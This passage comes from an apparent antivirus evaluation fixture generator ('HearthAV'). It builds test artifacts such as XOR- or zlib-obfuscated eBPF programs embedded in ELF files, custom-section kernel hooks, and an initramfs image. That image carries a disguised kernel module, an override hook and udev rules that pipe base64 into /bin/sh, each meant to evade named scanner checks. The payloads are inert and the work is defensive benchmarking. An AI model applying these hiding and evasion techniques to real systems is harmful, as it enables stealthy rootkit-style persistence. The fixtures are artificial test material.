        prog_sh_flags=0x2,  # SHF_ALLOC only — deliberately omits SHF_EXECINSTR!
    )
    art_b = write_artifact(
        out_dir,
        "ebpf/byp4_03b_custom_sec_hook.bpf.o",
        bpf_b,
        "BYP4-03B",
        variant,
    )
    art_b["sub_id"] = "BYP4-03B"

    # BYP4-03C: Zlib level-3 (0x78 0x5e header) compressed EM_BPF in user ELF .rodata
    map_c = struct.pack("<IIIIQ", 2, 4, 8, 512 + rng.randint(1, 127), rng.getrandbits(32)) + b"\x00" * 8
    bpf_c = build_em_bpf_elf(
        prog_sections=[("raw_tp/sys_enter", "tp_sys_enter_hook", hook_code)],
        license_str="GPL",
        map_bytes=map_c,
        comment_bytes=comment_c,
    )
    zlib_blob = zlib.compress(bpf_c, level=3)
    if not zlib_blob.startswith(b"\x78\x5e"):
        # Ensure deterministic 0x78 0x5e zlib header
        zlib_blob = zlib.compress(bpf_c, level=2)
    loader_c = _compile_rodata_blob_elf(zlib_blob, "packed_bpf_table", f"kseed_byp403c_{seed}_{variant}")
    zlib_off = loader_c.find(zlib_blob)
    if zlib_off < 0:
        raise RuntimeError("BYP4-03C verification failed: zlib blob not found in ELF .rodata")
    art_c = write_artifact(
        out_dir,
        "ebpf/byp4_03c_zlib5e_rodata_loader",
        loader_c,
        "BYP4-03C",
        variant,
        executable=True,
        audit_extra_blobs=[("bpf_c_plain", bpf_c)],
    )
    art_c["sub_id"] = "BYP4-03C"

    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[art_a, art_b, art_c],
        expected_exit_codes=[1],
        required_indicators=[
            "BPF_EMBEDDED_IN_USER_ELF",
            "BPF_OBFUSCATED_EMBEDDED_ELF",
            "BPF_HIGH_RISK_HELPER_CALL",
            "BPF_CUSTOM_SECTION_HIDDEN_HOOK",
        ],
        expected_evidence={
            "BYP4-03A": {
                "obfuscation": "xor_1b",
                "xor_key": xor_key,
                "embedded_offset": xor_off,
                "embedded_sha256": sha256_bytes(bpf_a),
                "program_sections": ["fmod_ret/__x64_sys_openat"],
                "helper_ids": [BPF_FUNC_PROBE_WRITE_USER, BPF_FUNC_OVERRIDE_RETURN],
            },
            "BYP4-03B": {
                "custom_section": ".text.hook",
                "hidden_targets": ["fmod_ret/__x64_sys_openat", "raw_tp/sys_enter"],
                "helper_ids": [BPF_FUNC_PROBE_WRITE_USER, BPF_FUNC_OVERRIDE_RETURN],
            },
            "BYP4-03C": {
                "compression": "zlib",
                "zlib_header_hex": zlib_blob[:2].hex(),
                "embedded_offset": zlib_off,
                "embedded_sha256": sha256_bytes(bpf_c),
                "program_sections": ["raw_tp/sys_enter"],
                "helper_ids": [BPF_FUNC_PROBE_WRITE_USER, BPF_FUNC_OVERRIDE_RETURN],
            },
        },
    )


def gen_byp4_04(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """
    BYP4-04 (Initramfs Cryptographic/Hook Evasion):
    Leaves `/init` and `cryptroot/crypttab` untouched, instead embedding:
      1. An executable override at allowlisted `scripts/init-bottom/udev` using hex-escaped
         `printf` + `base64 --decode | /bin/sh` (evading filename allowlist & narrow regex).
      2. A `usr/lib/udev/rules.d/99-early-fw.rules` rule using path-traversed
         `RUN+="/usr/lib/udev/../../bin/sh -c '... | base64 --decode | /bin/sh'"` and
         `PROGRAM="/bin/sh -c '...'"` (evading prefix allowlist & missing PROGRAM key).
      3. A compressed `.ko.xz` kernel module disguised at `lib/firmware/early.bin`
         (evading the `.ko*` extension-only inspection gate).
    """
    fid = "BYP4-04"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("amd", rng)
    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""

    # Strictly inert decoded payload string (never executed)
    inert_cmd = b"true # early stage check"
    b64_cmd = base64.b64encode(inert_cmd).decode("ascii")
    hex_cmd = "".join(f"\\x{b:02x}" for b in b"/sbin/mod_check")

    override_udev_hook = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "# Allowlisted filename override in scripts/init-bottom/udev (inert benchmark fixture)\n"
        "if false; then\n"
        f"  BIN=$(printf '{hex_cmd}')\n"
        f"  echo '{b64_cmd}' | base64 --decode | /bin/sh\n"
        "fi\n"
    ).encode("utf-8")

    udev_rule_evasion = (
        f"{marker_line}"
        "# Disguised early-boot udev hook (inert benchmark fixture)\n"
        f"ACTION==\"add\", SUBSYSTEM==\"block\", RUN+=\"/usr/lib/udev/../../bin/sh -c 'echo {b64_cmd} | base64 --decode | /bin/sh'\"\n"
        f"ACTION==\"add\", SUBSYSTEM==\"misc\", PROGRAM=\"/bin/sh -c 'printf {hex_cmd}'\"\n"
    ).encode("utf-8")

    # Compressed .ko.xz disguised as lib/firmware/early.bin
    disguised_ko_raw = shared_kos["d3_01_ko"]
    disguised_ko_xz = xz_compress_crc32(disguised_ko_raw, preset=6)

    entries = make_clean_base_entries(
        rng,
        include_clean_crypttab=True,
        extra_entries=[
            ("scripts/init-bottom", 0o040755, b""),
            ("scripts/init-bottom/udev", 0o100755, override_udev_hook),
            ("usr", 0o040755, b""),
            ("usr/lib", 0o040755, b""),
            ("usr/lib/udev", 0o040755, b""),
            ("usr/lib/udev/rules.d", 0o040755, b""),
            ("usr/lib/udev/rules.d/99-early-fw.rules", 0o100644, udev_rule_evasion),
            ("lib", 0o040755, b""),
            ("lib/firmware", 0o040755, b""),
            ("lib/firmware/early.bin", 0o100644, disguised_ko_xz),
        ],
    )
    seg1_cpio = build_cpio_newc(entries)
    seg1_zst = zstd_compress(seg1_cpio, level=3)
    image = seg0_raw + seg1_zst

    art = write_artifact(
        out_dir,
        "initramfs/byp4_04_hook_and_disguised_ko.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[
            ("seg0", seg0_raw),
            ("seg1_cpio", seg1_cpio),
            ("disguised_ko_raw", disguised_ko_raw),
        ],
    )
    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_SUSPICIOUS_HOOK",
            "INITRAMFS_UDEV_RUN_RULE_ADDED",
            "INITRAMFS_DISGUISED_KMOD",
            "LKM_HOOK_SYMBOLS_FTRACE",
        ],
        expected_evidence={
            "hook_override_path": "scripts/init-bottom/udev",
            "udev_rule_path": "usr/lib/udev/rules.d/99-early-fw.rules",
            "disguised_kmod_path": "lib/firmware/early.bin",
            "disguised_kmod_codec": "xz",
            "disguised_kmod_sha256": sha256_bytes(disguised_ko_raw),
        },
    )


# ---------------------------------------------------------------------------
# Main Orchestrator
# ---------------------------------------------------------------------------

def check_required_tools() -> None:
    missing = [t for t in ("gcc", "zstd") if shutil.which(t) is None]
    if missing:
        raise RuntimeError(f"Missing required build tools: {', '.join(missing)}")


def build_shared_kos(seed: int, variant: str) -> Dict[str, bytes]:
    rng = derive_rng(seed, "SHARED_KO", variant)
    d3_01_ko = build_ko_d3_01(seed, variant)
    d3_02_ko = build_ko_d3_02(seed, variant)
    clean_vendor_unsigned = build_ko_clean_vendor(
        seed, variant, vermagic=TARGET_VERMAGIC, mod_name="vendor_temp", salt="clean_vendor"
    )
    pkcs7_der = build_valid_pkcs7_der(clean_vendor_unsigned, rng)
    clean_vendor_signed = append_module_signature(clean_vendor_unsigned, pkcs7_der)
    clean_vendor_signed_zst = zstd_compress(clean_vendor_signed, level=3)
    return {
        "d3_01_ko": d3_01_ko,
        "d3_02_ko": d3_02_ko,
        "clean_vendor_unsigned_ko": clean_vendor_unsigned,
        "clean_vendor_signed_ko": clean_vendor_signed,
        "clean_vendor_signed_zst": clean_vendor_signed_zst,
    }


def generate_arena(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    check_required_tools()
    out_dir.mkdir(parents=True, exist_ok=True)
    for sub in ("initramfs", "lkm", "ebpf", "resilience"):
        (out_dir / sub).mkdir(parents=True, exist_ok=True)

    t0 = time.monotonic()
    shared_kos = build_shared_kos(seed, variant)

    generators: List[Tuple[str, Callable[[], Dict[str, Any]]]] = [
        ("D2-01", lambda: gen_d2_01(out_dir, seed, variant)),
        ("D2-02", lambda: gen_d2_02(out_dir, seed, variant)),
        ("D2-03", lambda: gen_d2_03(out_dir, seed, variant)),
        ("D2-04", lambda: gen_d2_04(out_dir, seed, variant, shared_kos)),
        ("D2-05", lambda: gen_d2_05(out_dir, seed, variant)),
        ("D2-06", lambda: gen_d2_06(out_dir, seed, variant)),
        ("D2-07", lambda: gen_d2_07(out_dir, seed, variant)),
        ("NEG-03", lambda: gen_neg_03(out_dir, seed, variant, shared_kos)),
        ("D3-01", lambda: gen_d3_01(out_dir, seed, variant, shared_kos)),
        ("D3-02", lambda: gen_d3_02(out_dir, seed, variant, shared_kos)),
        ("D3-03", lambda: gen_d3_03(out_dir, seed, variant, shared_kos)),
        ("D3-04", lambda: gen_d3_04(out_dir, seed, variant, shared_kos)),
        ("D3-05", lambda: gen_d3_05(out_dir, seed, variant)),
        ("D3-06", lambda: gen_d3_06(out_dir, seed, variant)),
        ("D3-07", lambda: gen_d3_07(out_dir, seed, variant)),
        ("NEG-04", lambda: gen_neg_04(out_dir, seed, variant, shared_kos)),
        ("NEG-05", lambda: gen_neg_05(out_dir, seed, variant)),
        ("D6-04-CPIO", lambda: gen_d6_04_cpio(out_dir, seed, variant)),
        ("BYP4-01", lambda: gen_byp4_01(out_dir, seed, variant)),
        ("BYP4-02", lambda: gen_byp4_02(out_dir, seed, variant, shared_kos)),
        ("BYP4-03", lambda: gen_byp4_03(out_dir, seed, variant)),
        ("BYP4-04", lambda: gen_byp4_04(out_dir, seed, variant, shared_kos)),
    ]

    fixtures: List[Dict[str, Any]] = []
    sha_lines: List[str] = []

    for _, fn in generators:
        ft0 = time.monotonic()
        rec = fn()
        rec["generation_seconds"] = round(time.monotonic() - ft0, 3)
        fixtures.append(rec)

        if "artifacts" in rec:
            for a in rec["artifacts"]:
                sha_lines.append(f"{a['sha256']}  {a['path']}")
        else:
            sha_lines.append(f"{rec['sha256']}  {rec['artifact_path']}")

    elapsed = round(time.monotonic() - t0, 3)
    manifest = {
        "schema_version": "1.0.0",
        "generator": "gen_kernel_arena.py",
        "arena_seed": seed,
        "variant": variant,
        "variant_description": (
            "inert_markers_embedded" if variant == "A" else "marker_free_structural_only"
        ),
        "target_kernel_release": TARGET_KERNEL_RELEASE,
        "fixture_count": len(fixtures),
        "artifact_count": len(sha_lines),
        "total_generation_seconds": elapsed,
        "fixtures": fixtures,
    }

    (out_dir / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    (out_dir / "SHA256SUMS").write_text("\n".join(sha_lines) + "\n", encoding="utf-8")
    return manifest


def parse_args(argv: Optional[List[str]] = None) -> argparse.Namespace:
    ap = argparse.ArgumentParser(
        description="HearthAV Research Branch 2 — Kernel, Initramfs, LKM & eBPF Evaluation Fixture Generator"
    )
    ap.add_argument("--out", required=True, type=Path, help="Output directory for generated fixtures and manifest.json")
    ap.add_argument("--seed", required=True, type=int, help="Deterministic PRNG seed (integer)")
    ap.add_argument("--variant", required=True, choices=("A", "B"), help="Fixture variant: A (inert markers) or B (marker-free)")
    return ap.parse_args(argv)


def main(argv: Optional[List[str]] = None) -> int:
    args = parse_args(argv)
    manifest = generate_arena(args.out, args.seed, args.variant)
    print(
        f"[gen_kernel_arena] Generated {manifest['fixture_count']} fixtures "
        f"({manifest['artifact_count']} artifacts, seed={args.seed}, variant={args.variant}) "
        f"in {manifest['total_generation_seconds']:.2f}s -> {args.out}"
    )
    for f in manifest["fixtures"]:
        extra = f" (+{len(f['artifacts']) - 1} sub)" if "artifacts" in f else ""
        print(
            f"  {f['id']:<10} [{f['label']:<10}] {f['artifact_path']}{extra} "
            f"({f['size_bytes']} B, {f['generation_seconds']:.2f}s)"
        )
    return 0


if __name__ == "__main__":
    sys.exit(main())
